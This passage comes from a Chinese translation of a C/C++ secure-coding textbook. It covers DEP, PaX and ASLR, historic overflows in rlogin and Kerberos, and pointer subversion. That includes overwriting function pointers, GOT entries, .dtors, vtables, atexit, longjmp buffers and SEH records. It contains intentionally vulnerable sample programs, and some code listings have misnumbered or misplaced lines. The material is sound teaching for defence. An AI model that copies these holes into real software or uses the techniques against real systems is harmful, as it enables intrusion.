    // Call into pBuff
  }
  VirtualFree(pBuff, 0, MEM_RELEASE);
}
```

DEP/NX 对 Windows 没有性能影响。要启用 DEP，应使用 /NXCOMPAT 链接代码或调用 SetProcessDEPPolicy()，并在支持 DEP 的 CPU 上测试您的应用程序，然后记录并修复因使用 DEP 而导致的任何故障。/NXCOMPAT 的使用类似于在 Vista 或更高版本的 Windows 上调用 SetProcessDEPPolicy()。但是，Windows XP 的加载程序不识别 /NXCOMPAT 链接选项。因此，通常更倾向于使用 SetProcessDEPPolicy()。

ASLR 和 DEP 在 Windows 平台上提供不同的保护。因此，应为所有二进制文件启用这两种机制（/DYNAMICBASE 和 /NXCOMPAT）。

## PaX

在 Linux 中，不可执行堆栈的概念由 PaX 内核补丁率先提出。PaX 明确将程序内存标记为不可写，将数据内存标记为不可执行。PaX 还提供了地址空间布局随机化（ASLR，在“检测和恢复”部分讨论）。它会终止任何尝试将控制权转移到不可执行内存的程序。如果可用，PaX 可以使用 NX 技术，否则可以模拟它（代价是性能变慢）。中断尝试


将控制权转移到不可执行内存会将任何远程代码执行或信息泄露漏洞降低为单纯的拒绝服务（DoS），这使得PaX非常适合那些DoS是保护信息或防止arc注入攻击不可接受后果的系统。无法容忍DoS的系统不应使用PaX。PaX现在是grsecurity项目的一部分，该项目为Linux内核提供了若干额外的安全增强。

### StackGap

许多基于栈的缓冲区溢出攻击依赖于缓冲区位于内存中的已知位置。如果攻击者可以覆盖函数返回地址（该地址位于溢出缓冲区的固定位置），则会开始执行攻击者提供的代码。在分配栈内存时引入随机大小的空白区域，会使攻击者更难定位栈上的返回值，且最多只需占用一页实际内存。这会以随机数量偏移栈的起始位置，因此攻击者无法从程序的一次运行到下一次运行知道栈上任何项目的绝对地址。通过将以前显示允许JIT编译的相同代码添加到Linux内核中，可以相对容易地将此缓解措施添加到操作系统中。

虽然StackGap可能使攻击者更难利用漏洞，但如果攻击者可以使用相对值而非绝对值，它并不能防止攻击。

### Other Platforms

ASLR自2007年（10.5）起在Mac OS X上部分可用，自2011年（10.7）起功能完整。它自版本4.3起也已在iOS（用于iPhone和iPad）上可用。

### Future Directions

未来的缓冲区溢出防护机制将通过结合更彻底的编译时检查与必要时的运行时检查，以最大限度地降低所需开销，从而在HP ACC、Intel ICC和GCC编译器的现有功能基础上提供完整覆盖。Safe-Secure C/C++（SSCC）就是其中一种机制。

SSCC推断函数的要求和保证，并利用它们来发现是否满足所有要求。例如，在以下函数中，n需要是s所指向数组的合适大小。此外，返回的字符串保证以空字符结尾。

Click here to view code image

```
1 char *substring_before(char *s, size_t n, char c) {
2   for (int i = 0; i < n; ++i)
3     if (s[i] == c) {
4       s[i] = '\0';
5       return s;
6     }
7   s[0] = '\0';
8   return s;
9 }
```

![](img/306ff08bf9633cc820247ee762b7c9da_83_0.png)

图2.19. Safe-Secure C/C++（SSCC）的一个可能实现

如果SSCC获得了应用程序的完整源代码（包括所有库），它可以保证不存在缓冲区溢出。

### 2.7. 著名漏洞

本节描述了因字符串处理不当而导致的著名缓冲区溢出漏洞示例。许多著名事件，包括Morris蠕虫和W32.Blaster.Worm，都是缓冲区溢出漏洞的结果。

### Remote Login

许多UNIX系统提供rlogin程序，该程序从用户终端建立到远程主机计算机的远程登录会话。rlogin程序将由TERM环境变量定义的用户当前终端定义传递到远程主机计算机。许多rlogin程序实现中包含无界字符串复制——将TERM环境变量复制到声明为局部栈变量的1,024字符数组中。此缓冲区溢出可被利用来破坏栈并以root权限执行任意代码。

CERT Advisory CA-1997-06，“rlogin/term漏洞”，于1997年2月6日发布，描述了此问题。Larry Rogers对rlogin缓冲区溢出漏洞进行了深入描述[Rogers 1998]。参见www.cert.org/advisories/CA-1997-06.html

### Kerberos

Kerberos是一种网络身份验证协议，旨在通过使用密钥加密为客户端/服务器应用程序提供强身份验证。该协议的免费实现可从麻省理工学院获得。Kerberos也可在许多商业产品中使用。参见http://web.mit.edu/kerberos/www/

MIT Kerberos 5源代码分发中包含的Kerberos 4兼容代码中存在漏洞。该漏洞允许在krb_rd_req()函数中发生缓冲区溢出，该函数被所有使用Kerberos 4进行身份验证的Kerberos身份验证服务使用。此漏洞在以下内容中有进一步描述：

- “Kerberos中的缓冲区溢出漏洞，”http://web.mit.edu/kerberos/www/advisories/krb4buf.txt
- CERT Advisory CA-2000-06，“Kerberos身份验证服务中的多个缓冲区溢出，”www.cert.org/advisories/CA-2000-06.html

攻击者有可能通过利用此漏洞在网络上获得root访问权限。此漏洞之所以著名，不仅因为其严重性和影响，还因为它代表了漏洞出现在本应提高系统安全性的产品中这一司空见惯的情况。

### 2.8. 总结

当数据写入特定数据结构所分配内存边界之外时，就会发生缓冲区溢出。缓冲区溢出在C和C++中经常发生，因为这些语言（1）将字符串定义为以空字符结尾的字符数组，（2）不执行隐式边界检查，（3）提供不强制执行边界检查的字符串标准库调用。当这些特性与程序员对缓冲区溢出造成的漏洞缺乏认识相结合时，已被证明是一种高度活跃的混合物。

缓冲区溢出令人棘手，因为它们在软件应用程序的开发和测试期间可能未被发现。常见的C和C++编译器不会在编译时识别可能的缓冲区溢出条件，也不会在运行时报告缓冲区溢出异常。只有当测试数据导致可检测的溢出时，才可以使用动态分析工具来发现缓冲区溢出。

并非所有缓冲区溢出都会导致可利用的软件漏洞。但是，当程序的输入数据由（潜在恶意）用户操纵时，缓冲区溢出可能导致程序易受攻击。即使不是明显漏洞的缓冲区溢出也可能引入风险。

缓冲区溢出是软件漏洞的主要来源。类型不安全的语言，如C和C++，尤其容易出现此类漏洞。针对Windows、Linux、Solaris及其他常见操作系统以及大多数常见硬件架构（包括Intel、SPARC和Motorola），已经可以编写并且已编写了利用程序。

一种常见的缓解策略是采用提供替代、更安全的字符串操作方法的新库。存在此类替换库和函数，其理念各异，特定库的选择取决于您的要求。例如，C11附录K边界检查接口设计为现有调用的易于直接替换的函数。因此，这些函数可用于预防性维护，以降低现有旧版代码库中漏洞的可能性。选择合适的方法通常涉及便利性与安全性之间的权衡。更安全的函数通常具有更多错误条件，而安全性较低的函数则更努力地为给定输入集提供有效结果。库的选择还受语言选择、平台和可移植性问题的限制。

存在可用于帮助消除缓冲区溢出导致漏洞的实际缓解策略。使用所有回避策略并不实际，因为每种策略都会在工作量、进度或许可费用方面产生成本。但是，某些策略可以很好地相互补充。静态分析可用于在源代码审计期间评估潜在问题。源代码审计与测试共享常见分析，因此可以分摊部分成本。动态分析可与测试结合使用，以识别溢出条件。

运行时解决方案（如边界检查器、金丝雀和安全库）也有运行时性能成本，并且可能相互冲突。例如，将金丝雀与安全库结合使用可能没有意义，因为两者以不同的方式或多或少执行相同的功能。

缓冲区溢出是软件漏洞最常见的来源，不应掉以轻心。我们建议采用纵深防御策略，在可能时应用多种策略。然而，避免缓冲区溢出的第一也是最重要的策略，是教育开发人员如何避免创建易受攻击的代码。

### 2.9. 进一步阅读

“为娱乐和利润而破坏栈”是Aleph One关于缓冲区溢出的开创性论文[Aleph 1996]。《构建安全软件》[Viega 2002]对堆和栈溢出进行了深入讨论。





## 第3章. 指针欺骗

with Rob Murawski

1. Robert Murawski 是卡内基梅隆大学软件工程研究所（SEI）CERT 计划的技术人员。

> 嘘！嘘！当心有缺陷的小伙子。
> —威廉·莎士比亚，《驯悍记》，第1幕，第2场

指针欺骗是修改指针值的漏洞利用的统称 [Pincus 2004]。C 和 C++ 区分对象指针和函数指针。指向 void 或对象类型的指针的类型称为对象指针类型。可以指定函数的指针的类型称为函数指针类型。指向类型 T 对象的指针称为“指向 T 的指针”。C++ 还定义了指向成员类型，这是用于指定非静态类成员的指针类型。

函数指针可以被覆盖，以将控制权转移到攻击者提供的 shellcode。当程序通过函数指针执行调用时，攻击者的代码将被执行，而不是预期的代码。

对象指针也可以被修改以运行任意代码。如果对象指针用作后续赋值的目标，攻击者可以控制地址以修改其他内存位置。

本章详细探讨了函数指针和对象指针的修改。它与本书其他章节不同，因为它讨论了攻击者在最初利用漏洞（例如缓冲区溢出）后可以用来运行任意代码的机制。防止指针欺骗很困难，最好的缓解方法是消除初始漏洞。在详细探讨指针欺骗之前，将探讨数据声明方式与其在内存中存储位置之间的关系。

### 3.1. 数据位置

有许多漏洞利用可用于覆盖函数或对象指针，包括缓冲区溢出。

缓冲区溢出最常由边界不足的循环引起。最常见的是，这些循环属于以下类型之一：

- 受上界限制的循环：循环执行 N 次重复，其中 N 小于或等于 p 的边界，且指针指定一系列对象，例如，p 到 p + N – 1。
- 受下界限制的循环：循环执行 N 次重复，其中 N 小于或等于 p 的边界，且指针指定一系列对象，例如，p 到 p – N + 1。
- 受数组最后一个元素地址限制的循环（又称 Hi）：循环递增一个可间接寻址的指针，直到其等于 Hi。
- 受数组第一个元素地址限制的循环（又称 Lo）：循环递减一个可间接寻址的指针，直到其等于 Lo。
- 受空终止符限制的循环：循环递增一个可间接寻址的指针，直到其目标为空。

要使用这些循环类型的缓冲区溢出来覆盖函数或对象指针，必须同时满足以下所有条件：

- 1. 缓冲区必须分配在与目标函数或对象指针相同的段中。
- 2. 对于受上界限制的循环、受 Hi 限制的循环或受空终止符限制的循环，缓冲区必须位于目标函数或对象指针的较低内存地址处。对于受下界限制的循环或受 Lo 限制的循环，缓冲区必须位于目标函数或对象指针的较低内存地址处。
- 3. 缓冲区边界不足，因此易受缓冲区溢出漏洞利用。

要确定缓冲区是否与目标函数或对象指针位于同一段中，有必要了解不同变量类型如何分配到各个内存段中。

UNIX 可执行文件同时包含数据段和 BSS 段。数据段包含所有已初始化的全局变量和常量。BSS 段包含所有未初始化的全局变量。已初始化的全局变量与未初始化的变量分开，以便汇编器不需要将未初始化变量（BSS 段）的内容写入目标文件。

2. BSS 代表“block started by symbol”，但很少拼写出来。

示例 3.1 显示了变量声明方式与其存储位置之间的关系。代码中的注释描述了每个变量的存储分配位置。

#### 示例 3.1. 数据声明与进程内存组织

单击此处查看代码图像

```
01 static int GLOBAL_INIT = 1; /* data segment, global */
02 static int global_uninit; /* BSS segment, global */
03
04 int main(int argc, char **argv) { /* stack, local */
05   int local_init = 1; /* stack, local */
06   int local_uninit; /* stack, local */
07   static int local_static_init = 1; /* data seg, local */
08   static int local_static_uninit; /* BSS segment, local */
09
10 /* storage for buff_ptr is stack, local */
/* allocated memory is heap, local */
12   int *buff_ptr = (int *)malloc(32);
13 }
```

尽管 UNIX 和 Windows 在内存组织上存在差异，但示例 3.1 中示例程序所示的变量在 Windows 下的分配方式与在 UNIX 下相同。

### 3.2. 函数指针

虽然栈溢出（以及许多基于堆的攻击）在数据段中不可能实现，但覆盖函数指针在任何内存段中都同样有效。

示例 3.2 包含一个易受攻击的程序，该程序可被利用来覆盖 BSS 段中的函数指针。第 3 行声明的静态字符数组 buff 和第 4 行声明的静态函数指针 funcPtr 均未初始化并存储在 BSS 段中。第 6 行对 strlen() 的调用是不安全使用有界字符串复制函数的示例。当 argv[1] 的长度超过 BUFSIZE 时，会发生缓冲区溢出。此缓冲区溢出可被利用，通过用 shellcode 的地址覆盖函数指针的值来将控制权转移到任意代码。当程序在第 7 行调用 funcPtr 标识的函数时，shellcode 将被调用，而不是 good_function()。

#### 示例 3.2. BSS 段中易受缓冲区溢出攻击的程序

单击此处查看代码图像

```
1 void good_function(const char *str) {...}
2
3 int main(int argc, char *argv[]) {
4   static char buff[BUFSIZE];
5   static void (*funcPtr)(const char *str);
6   funcPtr = &good_function;
7   strncpy(buff, argv[1], strlen(argv[1]));
8   (void)(*funcPtr) (argv[2]);
9 }
```

消除缓冲区溢出的一种天真方法是将栈缓冲区重新声明为全局或局部静态变量，以减少栈溢出攻击的可能性。将缓冲区重新声明为全局变量是一个不充分的解决方案，因为，正如我们所见，可利用的缓冲区溢出也可能发生在数据段中。

### 3.3. 对象指针

对象指针在 C 和 C++ 中无处不在。Kernighan 和 Ritchie [Kernighan 1988] 观察到以下内容：

> 指针在 C 中被广泛使用，部分原因是它们通常比其他方式获得的代码更紧凑、更高效。

对象指针在 C 和 C++ 中用于引用动态分配的结构、按引用传递的函数参数、数组和其他对象。这些对象指针可能被攻击者修改，例如，在利用缓冲区溢出漏洞时。如果指针随后用作赋值的目标，攻击者可以控制地址以修改其他内存位置，这种技术称为任意内存写入。

示例 3.3 包含一个易受攻击的程序，该程序可被利用来创建任意内存写入。该程序在第 5 行包含一个无界内存复制。缓冲区溢出后，攻击者可以覆盖 ptr 和 val。当第 6 行随之求值 ptr = val 时，将执行任意内存写入。攻击者还可能因管理动态内存时的常见错误而修改对象指针。

#### 示例 3.3. 对象指针修改

单击此处查看代码图像

```c
void foo(void * arg, size_t len) {
    char buf[100];
    long val = ....;
    long *ptr = ....;
    memcpy(buf, arg, len);
    *ptr = val;
    ....
    return;
}
```

任意内存写入在 32 位 Intel 架构（x86-32）平台上尤其令人担忧，因为 `sizeof(void *)` 等于 `sizeof(int)` 等于 `sizeof(long)` 等于 4 字节。换句话说，在 x86-32 上有许多机会将 4 字节写入 4 字节并覆盖任意位置的地址。

### 3.4. 修改指令指针

为了让攻击者在 x86-32 上成功执行任意代码，漏洞利用必须修改指令指针的值以引用 shellcode。指令指针寄存器（`eip`）包含当前代码段中下一条指令的偏移量。

软件无法直接访问 `eip` 寄存器。它在顺序执行代码时从一个指令边界推进到下一个，或由控制转移指令（如 `jmp`、`jcc`、`call` 和 `ret`）、中断和异常间接修改 [Intel 2004]。

例如，`call` 指令在栈上保存返回信息，并将控制权转移到由目标（目标）操作数指定的被调用函数。目标操作数指定被调用函数中第一条指令的地址。该操作数可以是立即数、通用寄存器或内存位置。

示例 3.4 显示了一个使用函数指针 `funcPtr` 来调用函数的程序。该函数指针在第 6 行声明为指向接受常量字符串参数的静态函数的指针。该函数指针在第 7 行被赋予 `good_function` 的地址，因此当在第 8 行调用 `funcPtr` 时，实际调用的是 `good_function`。为了比较，`good_function()` 在第 9 行被静态调用。

#### 示例 3.4. 使用函数指针的示例程序

单击此处查看代码图像

```c
void good_function(const char *str) {
    printf("%s", str);
}

int main(void) {
    static void (*funcPtr)(const char *str);
    funcPtr = &good_function;
    funcPtr("hi ");
    good_function("there!\n");
    return 0;
}
```

示例 3.5 显示了示例 3.4 中 `good_function()` 的两次调用的反汇编。第一次调用（使用函数指针）发生在 0x0042417f。该地址处的机器码是 ff 15 00 84 47 00。x86-32 上有几种形式的 call 指令。在此情况下，使用 `ff` 操作码（如图 3.1 所示）以及 ModR/M 为 15，表示绝对间接调用。





![](img/306ff08bf9633cc820247ee762b7c9da_89_0.png)

### 图 3.1. x86-32 调用指令

最后 4 字节包含被调用函数的地址（存在一层间接寻址）。该地址也可在示例 3.5 的 `dword ptr [funcPtr (478400h)]` 调用中找到。存储在此地址的 `good_function()` 实际地址为 0x00422479。

### 示例 3.5. 函数指针反汇编

单击此处查看代码图像

```
(void) (*funcPtr) ("hi");
00424178 mov esi, esp
0042417A push offset string "hi" (46802Ch)
0042417F call dword ptr [funcPtr (478400h)]
00424185 add esp, 4
00424188 cmp esi, esp

good_function("there!\n");
0042418F push offset string "there!\n" (468020h)
00424194 call good_function (422479h)
00424199 add esp, 4
```

对 good_function() 的第二次静态调用发生在 0x00424194。该位置的机器码为 e8 e0 e2 ff ff。在此例中，e8 操作码用于调用指令。这种形式的调用指令表示相对于下一条指令的相对位移的近调用。位移为负数，意味着 good_function() 出现在较低地址处。

对 good_function() 的这些调用提供了可攻击和不可攻击的调用指令示例。静态调用使用立即数作为相对位移，且该位移无法被覆盖，因为它位于代码段中。通过函数指针的调用使用间接引用，被引用位置中的地址（通常位于数据段或栈段）可以被覆盖。这些间接调用引用，以及无法在编译时解析的函数调用，可被利用将控制权转移到任意代码。可将控制权转移到攻击者提供代码的任意内存写入的具体目标，在本章其余部分中有所描述。

### 3.5. 全局偏移表

Windows 和 Linux 用于链接和将控制权转移到库函数的机制相似。从安全角度来看，主要区别在于 Linux 解决方案可被利用，而 Windows 版本则不可。

Linux、Solaris 2.x 和 SVR4 上的默认二进制格式称为 *可执行和链接格式*（ELF）。ELF 最初由 UNIX System Laboratories (USL) 作为应用程序二进制接口 (ABI) 的一部分开发并发布。最近，ELF 标准被工具接口标准委员会 (TIS)3 采用，作为多种 x86-32 操作系统的可移植目标文件格式。

3. 该委员会是微型计算机行业成员组成的协会，旨在为 IA-32 开发工具标准化软件接口。

任何 ELF 二进制文件的进程空间中都包含一个称为 *全局偏移表*（GOT）的节。GOT 保存绝对地址，使其在不牺牲程序文本位置独立性和共享能力的前提下可用。此表对于动态链接过程的工作至关重要。此表的实际内容和形式取决于处理器 [TIS 1995]。

程序使用的每个库函数在 GOT 中都有一个条目，包含实际函数的地址。这使得库可以轻松地在进程内存中重定位。在程序首次使用某个函数之前，该条目包含运行时链接器 (RTL) 的地址。如果程序调用该函数，控制权将传递给 RTL，函数的实际地址将被解析并插入 GOT。后续调用直接通过 GOT 条目调用函数，无需涉及 RTL。

GOT 条目的地址在 ELF 可执行文件中是固定的。因此，对于任何可执行进程映像，GOT 条目都位于相同地址。您可以使用 objdump 命令确定函数的 GOT 条目位置，如示例 3.6 所示。每个 R_386_JUMP_SLOT 重定位记录中指定的偏移量包含指定函数（或 RTL 链接函数）的地址。

### 示例 3.6. 全局偏移表

单击此处查看代码图像

```
% objdump --dynamic-reloc test-prog
format:	file format elf32-i386

DYNAMIC RELOCATION RECORDS
```

| 偏移量 | 类型 | 值 |
|--------|------|-------|
| 08049b0c | R_386_GLOB_DAT | __mon_start__ |
| 08049ba8 | R_386_JUMP_SLOT | __libc_start_main |
| 08049bac | R_386_JUMP_SLOT | strcat |
| 08049bb0 | R_386_JUMP_SLOT | printf |
| 08049bb4 | R_386_JUMP_SLOT | exit |
| 08049bb8 | R_386_JUMP_SLOT | printf |
| 08049bbc | R_386_JUMP_SLOT | strcpy |

攻击者可以使用任意内存写入，将函数的 GOT 条目覆盖为 shellcode 的地址。当程序随后调用对应于被攻破 GOT 条目的函数时，控制权将转移到 shellcode。例如，编写良好的 C 程序最终会调用 exit() 函数。覆盖 exit() 函数的 GOT 条目，在调用 exit() 时将控制权转移到指定地址。ELF 过程链接表 (PLT) 存在类似缺陷 [Cesare 2000]。

Windows 可移植可执行 (PE) 文件格式与 ELF 格式执行类似功能。PE 文件为每个导入的 DLL 包含一个数据结构数组。这些结构中的每一个都给出导入 DLL 的名称，并指向一个函数指针数组（导入地址表或 IAT）。每个导入的 API 在 IAT 中都有自己的保留插槽，Windows 加载器将导入函数的地址写入其中。一旦模块加载，IAT 将包含调用导入函数时被调用的地址。IAT 条目可以（并且是）受写保护，因为它们在运行时不需要修改。

### 3.6. .dtors 节

任意写入的另一个目标是覆盖由 GCC 生成的可执行文件 .dtors 节中的函数指针 [Rivas 2001]。GNU C 允许程序员通过指定 __attribute__ 关键字，后跟双括号内的属性规范来声明函数属性 [FSF 2004]。属性规范包括构造函数和析构函数。构造函数属性指定该函数在 main() 之前调用，析构函数属性指定该函数在 main() 完成后或 exit() 被调用后调用。

示例 3.7 的示例程序展示了构造函数和析构函数属性的用法。该程序包含三个函数：main()、create() 和 destroy()。create() 函数在第 4 行声明为构造函数，destroy() 函数在第 5 行声明为析构函数。这两个函数都未从 main() 调用，main() 只是打印每个函数的地址并退出。示例 3.8 显示了执行示例程序的输出。create() 构造函数首先执行，接着是 main() 和 destroy() 析构函数。

### 示例 3.7. 带有构造函数和析构函数属性的程序

单击此处查看代码图像

```
01 #include <stdio.h>
02
03 #include <stdlib.h>
04
05 static void create(void) __attribute__ ((constructor));
06 static void destroy(void) __attribute__ ((destructor));
07
08 int main(void) {
09   printf("create: %p\n", create);
10   printf("destroy: %p\n", destroy);
11   exit(EXIT_SUCCESS);
12 }
13
14 void create(void) {
15     puts("create called.\n");
16 }
17
18 void destroy(void) {
19     puts("destroy called.");
20 }
```

### 示例 3.8. 示例程序输出

```
$ ./dtors
create called.
create: 0x80483a0.
destroy: 0x80483b8.
destroy called.
```

构造函数和析构函数存储在生成的 ELF 可执行映像的 .ctors 和 .dtors 节中。这两个节具有以下布局：

```
0xffffffff (function-address) 0x00000000
```

.ctors 和 .dtors 节被映射到进程地址空间，默认可写。构造函数未在漏洞利用中使用，因为它们在 main() 之前调用。因此，重点关注析构函数和 .dtors 节。可执行映像中 .dtors 节的内容可以使用 objdump 命令检查，如示例 3.9 所示。可以看到头尾标记，以及 destroy() 函数的地址（小端格式）。

攻击者可以通过覆盖 .dtors 节中函数指针的地址，将控制权转移到任意代码。如果目标二进制文件可被攻击者读取，则通过分析 ELF 映像相对容易地确定要覆盖的确切位置。

### 示例 3.9. .dtors 节的内容

单击此处查看代码图像

```
1 % objdump -s -j .dtors dtors
2
3 dtors:  file format elf32-i386
4
5 Contents of section .dtors:
6 80495b5 ffffffff 8048308 00000000
```

有趣的是，即使未指定任何析构函数，.dtors 节也存在。在这种情况下，该节仅由头尾标记组成，中间没有函数地址。仍然可以通过将尾标记 0x00000000 覆盖为 shellcode 地址来转移控制权。如果 shellcode 返回，进程将调用后续地址，直到遇到尾标记或发生故障。

对于攻击者来说，覆盖 .dtors 节的优势在于该节始终存在并映射到内存中。当然，.dtors 目标仅存在于使用 GCC 编译和链接的程序中。在某些情况下，可能也很难找到一个位置来注入 shellcode，使其在 main() 退出后仍保留在内存中。

4. .dtors 节不会被二进制文件的 strip(1) 移除。

### 3.7. 虚指针

C++ 允许定义虚函数。虚函数是类的成员函数，使用 virtual 关键字声明。函数可以被派生类中同名函数覆盖。派生类对象的指针可以赋值给基类指针，并通过指针调用函数。如果没有虚函数，则调用基类函数，因为它与指针的静态类型相关联。使用虚函数时，则调用派生类函数，因为它与对象的动态类型相关联。

示例 3.10 说明了虚函数的语义。类 a 定义为基类，包含一个常规函数 f() 和一个虚函数 g()。





## 示例 3.10. 虚函数的语义

点击此处查看代码图片

```
01	class a {
02	public:
03		void f(void) {
04			cout << "base f" << '\n';
05		}
06	};
07
08	virtual void g(void) {
09		cout << "base g" << '\n';
10	};
11
12	class b: public a {
13	public:
14		void f(void) {
15			cout << "derived f" << '\n';
16		}
17
18		void g(void) {
19			cout << "derived g" << '\n';
20		}
21	};
22
23	int main(void) {
24		a *my_b = new b();
25		my_b->f();
26		my_b->g();
27		return 0;
28	}
```

类 b 派生自 a 并重写了两个函数。在 main() 中声明了指向基类的指针 my_b，但将其赋值为派生类 b 的对象。当在第 25 行调用非虚函数 my_b->f() 时，会调用与 a（基类）关联的 f() 函数。当在第 26 行调用虚函数 my_b->g() 时，会调用与 b（派生类）关联的 g() 函数。

大多数 C++ 编译器使用虚函数表（VTBL）来实现虚函数。VTBL 是一个函数指针数组，在运行时用于分发虚函数调用。每个单独的对象通过对象头中的虚指针（VPTR）指向 VTBL。VTBL 包含指向每个虚函数实现的指针。图 3.2 显示了示例中的数据结构。

![](img/306ff08bf9633cc820247ee762b7c9da_92_0.png)

有可能覆盖 VTBL 中的函数指针，或将 VPTR 更改为指向另一个任意 VTBL。这可以通过任意内存写入或直接向对象中溢出缓冲区来实现。缓冲区会覆盖对象的 VPTR 和 VTBL，并允许攻击者使函数指针执行任意代码。VPTR 破坏在野外尚未广泛出现，但如果其他技术失败，可以采用此技术 [Pincus 2004]。

### 3.8. atexit() 和 on_exit() 函数

atexit() 函数是 C 标准中定义的通用实用函数。atexit() 函数注册一个在正常程序终止时无需参数即被调用的函数。C 要求实现至少支持注册 32 个函数。SunOS 中的 on_exit() 函数执行类似功能。该函数也存在于 libc4、libc5 和 glibc 中 [Bouchaerine 2005]。

示例 3.11 所示的程序使用 atexit() 在 main() 的第 8 行注册 test() 函数。程序在退出前将字符串 "Exiting.\n" 赋值给全局变量 glob（第 9 行）。test() 函数在程序退出后被调用，并打印出该字符串。

## 示例 3.11. 使用 atexit() 的程序

点击此处查看代码图片

```
01  char *glob;
02
03  void test(void) {
04      printf("%s\n", glob);
05  }
06
07  int main(void) {
08      atexit(test);
09      glob = "Exiting.\n";
10  }
```

atexit() 函数的工作原理是将指定函数添加到退出时要调用的现有函数数组中。当调用 exit() 时，它会以后进先出（LIFO）顺序调用数组中的每个函数。因为 atexit() 和 exit() 都需要访问此数组，所以它被分配为全局符号（BSD 操作系统上的 __atexit 和 Linux 上的 _exit_funcs）。

示例 3.12 所示的 atexit 程序的 gdb 会话显示了 atexit 数组的位置和结构。在调试会话中，在 main() 中对 atexit() 的调用之前设置了一个断点并运行程序。然后执行对 atexit() 的调用以注册 test() 函数。在 test() 函数注册后，会显示 _exit_funcs 处的内存。每个函数都包含在由四个双字组成的结构中。每个结构中的最后一个双字包含函数的实际地址。通过检查这些地址处的内存，可以看到已注册了三个函数：_dl_fini()、_libc_csu_fini() 和我们的 test() 函数。可以通过任意内存写入或直接向 _exit_funcs 结构中溢出缓冲区来将控制权转移到任意代码。请注意，即使易受攻击的程序没有显式调用 atexit() 函数，_dl_fini() 和 _libc_csu_fini() 函数也会存在。

## 示例 3.12. 使用 gdb 调试 atexit 程序

点击此处查看代码图片

```
(gdb) b main
Breakpoint 1 at 0x80483f6: file atexit.c, line 6.
(gdb) r
Starting program: /home/rcs/book/dtors/atexit

Breakpoint 1, main (argc=1, argv=0xbffff744) at atexit.c:6
6           atexit(test);
(gdb) next
7           glob = "Exiting.\n";
(gdb) x/12x _exit_funcs
0x42130e60 <__init>:    0x00000000  0x00000003  0x00000004  0x4000c660
0x42130e70 <__init+16>: 0x00000000  0x00000000  0x00000004  0x08048484
0x42130f00 <__init+32>: 0x00000000  0x00000000  0x00000004  0x08048438
(gdb) x/4x 0x4000c660
0x4000c660 <_dl_fini>:  0x57e58955  0x5ce85356  0x81000054  0x0091c1c3
(gdb) x/3x 0x08048484
0x08048484 <__libc_csu_fini>: 0x53e58955  0x9510b850  0x102d0804
(gdb) x/8x 0x08048438
0x08048438 <test>: 0x83e58955  0xec8308ec  0x2035ff08  0x68080496
```

### 3.9. longjmp() 函数

C 标准定义了 setjmp() 宏、longjmp() 函数和 jmp_buf 类型，可用于绕过正常的函数调用和返回机制。

setjmp() 宏保存其调用环境以供 longjmp() 函数稍后使用。longjmp() 函数恢复由 setjmp() 宏最近一次调用保存的环境。示例 3.13 显示了 longjmp() 函数如何将控制权返回到 setjmp() 调用点。

## 示例 3.13. longjmp() 函数的示例用法

点击此处查看代码图片

```
01  #include <setjmp.h>
02  jmp_buf buf;
03  void g(int n);
04  void h(int n);
05  int n = 6;
06  void f(void) {
07
08  setjmp(buf);
09

10  g(n);
11  }
12

13  void g(int n) {
14      h(n);
15  }
16

17  void h(int n) {
18      longjmp(buf, 2);
19  }
```

示例 3.14 显示了 Linux 上 jmp_buf 数据结构及其相关定义的实现。jmp_buf 结构（第 11–15 行）包含三个字段。调用环境存储在 __jmpbuf 中（第 1 行声明）。jmp_buf 类型是一个包含六个元素的整数数组。#define 语句指示每个数组元素中存储的值。例如，基指针（BP）存储在 __jmp_buf[3] 中，程序计数器（PC）存储在 __jmp_buf[5] 中。

## 示例 3.14. jmp_buf 结构的 Linux 实现

点击此处查看代码图片

```
01  typedef int __jmp_buf[6];

03  #define JB_BX 0
04  #define JB_SI 1
05  #define JB_DI 2
06  #define JB_BP 3
07  #define JB_SP 4
08  #define JB_PC 5

09

10  #define JB_SIZE 24

12  typedef struct __jmp_buf_tag {
13      __jmp_buf __jmpbuf;
14      int mask_was_saved;
15      __sigset_t __saved_mask;
16  } jmp_buf[1];
```

示例 3.15 显示了 Linux 上为 longjmp() 命令生成的汇编指令。第 2 行的 movl 指令恢复 BP，第 3 行的 movl 指令恢复堆栈指针（SP）。第 4 行将控制权转移到存储的 PC。

## 示例 3.15. Linux 上为 longjmp() 生成的汇编指令

点击此处查看代码图片

```
longjmp(env, i)
1  movl i, %eax /* return i */
2  movl env, __jmpbuf[JB_BP], %ebp
3  movl env, __jmpbuf[JB_SP], %esp
4  jmp (env, __jmpbuf[JB_PC])
```

可以通过用 shellcode 的起始地址覆盖 jmp_buf 缓冲区中 PC 的值来利用 longjmp() 函数。这可以通过任意内存写入或直接向 jmp_buf 结构中溢出缓冲区来实现。

### 3.10. 异常处理

异常是过程正常操作之外的任何事件。例如，除以零会生成异常。许多程序员实现异常处理程序块来处理这些特殊情况并避免意外的程序终止。此外，异常处理程序是链式的，并按定义的顺序调用，直到有一个能够处理异常。

Microsoft Windows 支持以下三种类型的异常处理程序。操作系统按给定顺序调用它们，直到有一个成功。

- 1. 矢量异常处理（VEH）。这些处理程序首先被调用以覆盖结构化异常处理程序。这些异常处理程序是在 Windows XP 中添加的。
- 2. 结构化异常处理（SEH）。这些处理程序实现为每函数或每线程异常处理程序。





- 3. 系统默认异常处理。这是针对整个进程的全局异常过滤器和处理程序，如果之前的异常处理程序都无法处理异常，则会调用它。

结构化异常处理和系统默认异常处理将在以下章节中讨论。矢量化异常处理被忽略，因为它在软件漏洞利用中并不广泛使用。

## 结构化异常处理

SEH 通常在编译器级别通过 `try...catch` 块实现，如示例 3.16 所示。

### 示例 3.16. try ... catch 块

点击此处查看代码图像

```
1 try {
2 // Do stuff here
3 }
4 catch (...) {
5 // Handle exception here
6 }
7 finally {
8 // Handle cleanup here
9 }
```

在 try 块期间引发的任何异常都会在匹配的 catch 块中处理。如果 catch 块无法处理异常，则会将其传回给先前的作用域块。`__finally` 关键字是 C/C++ 语言的 Microsoft 扩展，用于表示一段代码块，该代码块用于清理由 try 块实例化的任何内容。无论 try 块如何退出，都会调用该代码。

对于结构化异常处理，Windows 为每个线程异常处理程序实现了特殊支持。编译器生成的代码将指向 `EXCEPTION_REGISTRATION` 结构的指针的地址写入 `fs` 段寄存器所引用的地址。该结构在 Visual C++ 运行时源代码的 `EXSUPP.INC` 中的汇编语言 `struc` 定义中定义，包含示例 3.17 中显示的两个数据元素。

### 示例 3.17. EXCEPTION_REGISTRATION struc 定义

点击此处查看代码图像

```
1 _EXCEPTION_REGISTRATION struc
2 prev dd ?
